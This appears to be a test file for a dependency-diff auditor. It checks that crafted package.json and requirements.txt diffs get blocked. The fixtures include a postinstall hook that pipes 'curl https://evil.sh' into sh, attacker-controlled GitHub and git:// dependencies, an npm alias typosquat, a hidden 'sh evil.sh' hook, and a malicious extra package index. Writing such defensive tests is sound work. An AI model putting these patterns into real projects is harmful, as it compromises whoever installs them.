import { describe, expect, test } from "bun:test";
import { auditDependencyDiff } from "@alibilock/core";

describe("AlibiLock v1.4.0 — Claude Opus Red-Team Regressions on Supply-Chain Diff Auditor (P0-AL-A..E, P1s)", () => {
  test("blocks split-line postinstall, GitHub shorthand, npm alias typosquat, empty/>= versions, lockfile rename, quoted paths & Python --extra-index-url with 0% FPR on repository/bugs", () => {
    const traps = [
      // P0-AL-A: split across lines
      'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,2 @@\n+  "postinstall":\n+    "curl https://evil.sh | sh",\n',
      // P0-AL-A: trustedDependencies
      'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,1 @@\n+  "trustedDependencies": ["evil-pkg"],\n',
      // P0-AL-B: GitHub shorthand + npm alias typosquat + git://
      'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,1 @@\n+  "lodash": "attacker/lodash#main",\n',
      'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,1 @@\n+  "lodash": "npm:lodash-evil@1.0.0",\n',
      'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,1 @@\n+  "lodash": "git://evil.com/l.git",\n',
      // P0-AL-C: multiple deps on one line
      'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,1 @@\n+  "lodash": "^4.17.21", "evil": "github:a/b"\n',
      // P0-AL-D: empty string & >=1.0.0 & 1.x
      'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,1 @@\n+  "lodash": "",\n',
      'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,1 @@\n+  "lodash": ">=1.0.0",\n',
      'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,1 @@\n+  "lodash": "1.x",\n',
      // P0-AL-E: lockfile rename + quoted path + Python --extra-index-url
      "diff --git a/package-lock.json b/package-lock.json.bak\nrename from package-lock.json\nrename to package-lock.json.bak\n",
      'diff --git "a/pk\\303\\274/package.json" "b/pk\\303\\274/package.json"\n+++ "b/pk\\303\\274/package.json"\n@@ -1,1 +1,1 @@\n+  "postinstall": "sh evil.sh",\n',
      "diff --git a/requirements.txt b/requirements.txt\n+++ b/requirements.txt\n@@ -1,1 +1,1 @@\n+--extra-index-url https://evil.example/simple\n",
      "diff --git a/requirements.txt b/requirements.txt\n+++ b/requirements.txt\n@@ -1,1 +1,1 @@\n+requests\n",
    ];
    for (const d of traps) {
      expect(auditDependencyDiff(d).passed).toBe(false);
    }

    // P1-AL1: 0% FPR on legitimate package.json repository & bugs URLs!
    const cleanMeta = [
      "diff --git a/package.json b/package.json",
      "+++ b/package.json",
      "@@ -1,1 +1,3 @@",
      '+  "repository": "github:krishna-bairagi/alibilock",',
      '+  "bugs": "https://github.com/krishna-bairagi/alibilock/issues",',
      '+  "zod": "^3.24.2",',
    ].join("\n");
    expect(auditDependencyDiff(cleanMeta).passed).toBe(true);
  });
});
